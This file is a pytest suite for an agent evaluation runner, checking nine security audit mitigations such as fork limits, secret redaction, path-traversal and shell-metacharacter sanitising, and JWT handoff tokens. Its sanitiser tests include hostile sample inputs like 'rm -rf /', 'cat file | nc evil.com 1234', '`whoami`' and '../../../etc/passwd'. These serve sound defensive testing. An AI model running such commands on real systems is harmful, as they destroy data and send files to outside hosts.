"""
test_security_audit.py

Comprehensive test suite validating all 9 Enterprise Security Audit mitigations.
Each test maps to one or more numbered audit points from the implementation plan.
"""

import concurrent.futures
import types
from unittest.mock import AsyncMock, patch

import pytest

# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #1 — DoS: MAX_ENGINE_ATTEMPTS cap
# ──────────────────────────────────────────────────────────────────────────────


def test_dos_attempt_cap():
    """Verify that run_evaluation caps attempts at MAX_ENGINE_ATTEMPTS."""
    from eval_runner.engine import MAX_ENGINE_ATTEMPTS

    assert MAX_ENGINE_ATTEMPTS == 50, "Engine must enforce a hard cap of 50 attempts."


@pytest.mark.asyncio
async def test_dos_attempt_cap_clamp(monkeypatch, tmp_path):
    """Requesting more than MAX_ENGINE_ATTEMPTS should be clamped."""
    from eval_runner import config, engine

    monkeypatch.setattr(config, "RUN_LOG_DIR", tmp_path)

    scenario = {
        "id": "dos-test",
        "workflow": {"nodes": [{"id": "t1", "task_description": "test"}], "edges": []},
    }

    with patch(
        "eval_runner.engine.AgentAdapterRegistry.call_agent", new_callable=AsyncMock
    ) as mock:
        mock.return_value = {"action": "final_answer", "summary": "ok"}
        results = await engine.run_evaluation(scenario, attempts=100)
        # Should have been clamped to 50
        assert len(results) == 50


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #6 — Fork Bomb Prevention
# ──────────────────────────────────────────────────────────────────────────────


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #6 — Fork Bomb Prevention
# ──────────────────────────────────────────────────────────────────────────────


def test_fork_bomb_depth(monkeypatch, tmp_path):
    """SessionManager.fork() must raise at MAX_FORK_DEPTH."""
    from eval_runner import config
    from eval_runner.session import MAX_FORK_DEPTH, SessionManager

    monkeypatch.setattr(config, "RUN_LOG_DIR", tmp_path)

    scenario = {
        "id": "fork-depth",
        "workflow": {"nodes": [], "edges": []},
        "_fork_depth": MAX_FORK_DEPTH,
    }
    session = SessionManager("security_fork_test", scenario)
    with pytest.raises(RuntimeError, match="Fork Bomb Prevention"):
        session.fork([], {})


@pytest.mark.asyncio
async def test_fork_bomb_breadth(monkeypatch, tmp_path):
    """Branch action with too many branches should be rejected."""
    from eval_runner import config
    from eval_runner.engine import AgentAdapterRegistry
    from eval_runner.session import MAX_FORK_BREADTH, SessionManager

    monkeypatch.setattr(config, "RUN_LOG_DIR", tmp_path)

    scenario = {
        "id": "fork-breadth",
        "workflow": {"nodes": [{"id": "t1", "task_description": "test"}], "edges": []},
        "max_turns": 2,
    }

    async def mock_agent(payload, protocol="http"):
        return {
            "action": "branch",
            "branches": [{"name": f"b{i}", "message": "x"} for i in range(MAX_FORK_BREADTH + 1)],
        }

    monkeypatch.setattr(AgentAdapterRegistry, "call_agent", mock_agent)
    session = SessionManager("security_breadth_test", scenario)
    # Should not crash — it simply breaks the loop
    results = await session.execute_tasks(1)
    assert results is not None


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #8 — Prototype Pollution / Frozen Context
# ──────────────────────────────────────────────────────────────────────────────


def test_context_immutability():
    """Frozen dataclass must reject attribute assignment."""
    from eval_runner.context import EvaluationContext, TurnContext

    ctx = EvaluationContext(identifier="x", scenario_data={"a": 1})
    with pytest.raises(AttributeError):
        ctx.identifier = "hacked"

    turn = TurnContext(task_id="t", turn_number=1, current_message="hi", history=[])
    with pytest.raises(AttributeError):
        turn.task_id = "hacked"


def test_context_history_deep_copy():
    """Mutating the original list should not affect the TurnContext history."""
    from eval_runner.context import TurnContext

    original = [{"role": "user", "content": "hello"}]
    turn = TurnContext(task_id="t1", turn_number=1, current_message="hi", history=original)

    # history is converted to tuple, so mutation of original list is irrelevant
    original.append({"role": "agent", "content": "world"})
    assert len(turn.history) == 1

    # Also verify the internal dict was deep-copied
    original[0]["content"] = "MUTATED"
    assert turn.history[0]["content"] == "hello"


def test_evaluation_context_frozen_dicts():
    """scenario_data and metadata should be read-only MappingProxyType."""
    from eval_runner.context import EvaluationContext

    ctx = EvaluationContext(identifier="x", scenario_data={"key": "val"}, metadata={"m": 1})
    assert isinstance(ctx.scenario_data, types.MappingProxyType)
    assert isinstance(ctx.metadata, types.MappingProxyType)

    with pytest.raises(TypeError):
        ctx.scenario_data["key"] = "hacked"

    with pytest.raises(TypeError):
        ctx.metadata["m"] = 999


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #2 — PII / Secret Redaction
# ──────────────────────────────────────────────────────────────────────────────


def test_sanitize_jwt():
    """JWT tokens must be redacted."""
    from eval_runner.events import sanitize_payload

    data = {
        "token": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIn0.Q_w2AVguFXmVt"  # noqa: E501, G4, I1, J9, M0, NTY3, RG9, ZSI6
    }
    result = sanitize_payload(data)
    assert "[REDACTED_JWT]" in result["token"]


def test_sanitize_aws_key():
    """AWS Access Key IDs must be redacted."""
    from eval_runner.events import sanitize_payload

    data = {"key": "AKIAIOSFODNN7EXAMPLE"}
    result = sanitize_payload(data)
    assert "[REDACTED_AWS_KEY]" in result["key"]


def test_sanitize_github_token():
    """GitHub PATs (ghp_) and OAuth tokens (gho_) must be redacted."""
    from eval_runner.events import sanitize_payload

    data_pat = {"token": "ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijkl"}
    result_pat = sanitize_payload(data_pat)
    assert "[REDACTED_GITHUB_TOKEN]" in result_pat["token"]

    data_oauth = {"token": "gho_ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijkl"}
    result_oauth = sanitize_payload(data_oauth)
    assert "[REDACTED_GITHUB_TOKEN]" in result_oauth["token"]


def test_sanitize_bearer_token():
    """Bearer authorization headers must be redacted."""
    from eval_runner.events import sanitize_payload

    data = {"auth": "Bearer sk-live-abc123xyz456"}
    result = sanitize_payload(data)
    assert "Bearer [REDACTED]" in result["auth"]


def test_sanitize_preserves_literal_data_and_safe_log_rendering(caplog):
    """Sanitization is lossless for literal braces; rendering never evaluates them."""
    import json
    import logging

    from eval_runner.events import sanitize_payload

    data = {"payload": '{"instruction":"{malicious_format}","nested":{"value":1}}'}
    result = sanitize_payload(data)
    assert result == data
    assert sanitize_payload(result) == result
    assert json.loads(result["payload"])["instruction"] == "{malicious_format}"
    with caplog.at_level(logging.WARNING):
        logging.getLogger(__name__).warning("Observed payload: %s", result["payload"])
    assert result["payload"] in caplog.text


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #4 — Plugin Timeout Enforcement
# ──────────────────────────────────────────────────────────────────────────────


def test_plugin_timeout(monkeypatch):
    """A hanging plugin hook should be terminated after PLUGIN_TIMEOUT."""
    import threading

    from eval_runner import plugins

    monkeypatch.setattr(plugins, "PLUGIN_TIMEOUT", 0.05)
    stop_event = threading.Event()

    def hanging_hook():
        stop_event.wait(5.0)

    try:
        with pytest.raises(concurrent.futures.TimeoutError):
            plugins._invoke_with_timeout(hanging_hook)
    finally:
        stop_event.set()


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #5 — Sandbox Escape / Chroot
# ──────────────────────────────────────────────────────────────────────────────


def test_sandbox_path_traversal_key():
    """Path traversal in state keys must be neutralized."""
    from eval_runner.tool_sandbox import ToolSandbox

    assert ToolSandbox._sanitize_path("../../../etc/passwd") == "vfs:/passwd"
    assert ToolSandbox._sanitize_path("..\\..\\windows\\system32") == "vfs:/system32"
    assert ToolSandbox._sanitize_path("safe_key") == "safe_key"


def test_sandbox_path_traversal_value():
    """Path traversals in values must also be neutralized."""
    from eval_runner.tool_sandbox import ToolSandbox

    result = ToolSandbox._sanitize_value("../../../etc/passwd")
    assert "../" not in result
    assert "..\\" not in result


def test_sandbox_shell_metachar_strip():
    """Shell meta-characters must be removed from emitted values."""
    from eval_runner.tool_sandbox import ToolSandbox

    assert ";" not in ToolSandbox._sanitize_value("ls; rm -rf /")
    assert "|" not in ToolSandbox._sanitize_value("cat file | nc evil.com 1234")
    assert "&&" not in ToolSandbox._sanitize_value("true && malicious")
    assert "`" not in ToolSandbox._sanitize_value("`whoami`")


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #3 — CLI Namespace Isolation
# ──────────────────────────────────────────────────────────────────────────────


def test_cli_no_extend_cli():
    """BaseEvalPlugin must NOT have an extend_cli method (deprecated)."""
    from eval_runner.plugins import BaseEvalPlugin

    assert not hasattr(BaseEvalPlugin, "extend_cli"), (
        "extend_cli was deprecated in favor of on_register_commands."
    )


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #7 — Repro Script RCE Prevention
# ──────────────────────────────────────────────────────────────────────────────


def test_repro_script_txt_extension(tmp_path, monkeypatch):
    """Reproduction scripts must be emitted as .txt, not .py/.sh."""
    from eval_runner.context import EvaluationContext
    from eval_runner.reporting_plugin import ReportingPlugin

    monkeypatch.chdir(tmp_path)
    ctx = EvaluationContext(identifier="rce-test", scenario_data={})
    plugin = ReportingPlugin()
    plugin.generate_repro_script(ctx)

    repro = tmp_path / "reports" / "repro" / "repro_rce-test.txt"
    assert repro.exists(), "Repro script should be a .txt file"
    assert not (tmp_path / "reports" / "repro" / "repro_rce-test.py").exists()
    assert not (tmp_path / "reports" / "repro" / "repro_rce-test.sh").exists()


def test_repro_script_rce_strip(tmp_path, monkeypatch):
    """os.system and subprocess strings must be stripped from repro scripts."""
    from eval_runner.context import EvaluationContext
    from eval_runner.reporting_plugin import ReportingPlugin

    monkeypatch.chdir(tmp_path)
    ctx = EvaluationContext(identifier="rce-strip", scenario_data={})
    plugin = ReportingPlugin()
    plugin.generate_repro_script(ctx)

    repro = tmp_path / "reports" / "repro" / "repro_rce-strip.txt"
    content = repro.read_text()
    assert "os.system" not in content
    assert "subprocess" not in content


# ──────────────────────────────────────────────────────────────────────────────
# Audit Point #9 — Plugin GUI Hijacking / JWT Handoff
# ──────────────────────────────────────────────────────────────────────────────


def test_auth_jwt_generation():
    """Verify that generate_handoff_token creates a short-lived HS256 JWT."""
    import jwt

    from eval_runner.console.auth import generate_handoff_token, get_jwt_secret

    token = generate_handoff_token()
    decoded = jwt.decode(token, get_jwt_secret(), algorithms=["HS256"], audience="agentv-plugin")

    assert decoded["sub"] == "admin-user"
    assert decoded["aud"] == "agentv-plugin"
    assert decoded["scope"] == "console-handoff"
    assert "exp" in decoded


def test_auth_handoff_token_audience_binding():
    """
    Audit Point #9: Verify that handoff tokens are audience-bound and carry
    unique jti values (replay prevention). The token must not be decodable
    with an incorrect audience — ensuring plugins cannot be impersonated by
    tokens issued for a different audience.
    """
    import jwt

    from eval_runner.console.auth import generate_handoff_token, get_jwt_secret

    t1 = generate_handoff_token(sub="user-a", plugin_id="plugin-x")
    t2 = generate_handoff_token(sub="user-a", plugin_id="plugin-x")

    d1 = jwt.decode(t1, get_jwt_secret(), algorithms=["HS256"], audience="agentv-plugin")
    d2 = jwt.decode(t2, get_jwt_secret(), algorithms=["HS256"], audience="agentv-plugin")

    # Each token must have a unique jti for replay prevention.
    assert d1["jti"] != d2["jti"]
    assert d1["plugin_id"] == "plugin-x"
    assert d1["aud"] == "agentv-plugin"

    # Token must be rejected for an incorrect audience.
    with pytest.raises(jwt.InvalidAudienceError):
        jwt.decode(t1, get_jwt_secret(), algorithms=["HS256"], audience="wrong-audience")


def test_auth_handoff_decorator():
    """
    Audit Point #9 (enforcement): Verify that the handoff_required decorator
    rejects missing, invalid, and expired tokens — and admits valid ones.
    This is the route-guard primitive consumed by enterprise extensions.
    """
    from flask import Flask, jsonify

    from eval_runner.console.auth import generate_handoff_token, handoff_required

    app = Flask(__name__)

    @app.route("/test-handoff")
    @handoff_required
    def protected():
        return jsonify({"status": "ok"})

    valid_token = generate_handoff_token()

    with app.test_client() as tc:
        # No token → 401
        r = tc.get("/test-handoff")
        assert r.status_code == 401
        assert "Handoff token required" in r.get_json()["error"]

        # Invalid token → 401
        r = tc.get("/test-handoff?token=invalid-garbage")
        assert r.status_code == 401
        assert "Invalid token" in r.get_json()["error"]

        # Valid token → 200
        r = tc.get(f"/test-handoff?token={valid_token}")
        assert r.status_code == 200
        assert r.get_json()["status"] == "ok"
